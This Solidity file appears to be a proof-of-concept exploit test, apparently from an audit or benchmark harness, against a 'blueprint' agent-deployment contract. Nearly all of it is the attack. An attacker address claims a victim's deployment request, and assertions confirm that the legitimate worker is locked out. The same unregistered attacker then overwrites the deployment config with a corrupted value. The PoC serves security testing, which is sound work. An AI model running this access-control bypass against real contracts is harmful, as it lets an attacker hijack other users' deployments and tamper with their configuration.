// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L13_r1 is ExhibitHarness {
    address private constant VICTIM = address(0xBEEF);
    address private constant ATTACKER = address(0xA77A);
    address private constant WORKER = address(0x1234);

    bytes32 private constant PROJ1 = bytes32(uint256(1));
    bytes32 private constant PROJ2 = bytes32(uint256(2));

    string private constant PROPOSAL = "proposal";
    string private constant SERVER = "https://server";
    string private constant CORRUPTED = "corrupted-config";

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, 1000e18);
        mockToken.mint(ATTACKER, 1000e18);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgentRequest(address user, bytes32 projectId) private returns (bytes32 requestID) {
        vm.prank(user);
        requestID = blueprint.createAgentWithToken(
            projectId, PROPOSAL, address(0), SERVER, address(mockToken)
        );
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupPayment();

        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 req1 = _createAgentRequest(VICTIM, PROJ1);
        bytes32 req2 = _createAgentRequest(VICTIM, PROJ2);

        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerSubmitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", PROJ1, req1)
        );
        assertTrue(okBefore, "legitimate worker could not claim before attack");

        vm.prank(ATTACKER);
        bool claimed = blueprint.submitDeploymentRequest(PROJ2, req2);
        assertTrue(claimed, "attacker claim failed");

        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerSubmitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", PROJ2, req2)
        );
        assertFalse(okAfter, "legitimate worker still able to claim after attack");

        bytes memory updateData = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken),
            PROJ2,
            req2,
            CORRUPTED
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("unregisteredWorkerUpdatesConfig", address(blueprint), updateData);
        assertTrue(ok, "unregistered attacker could not update deployment config");
    }
}
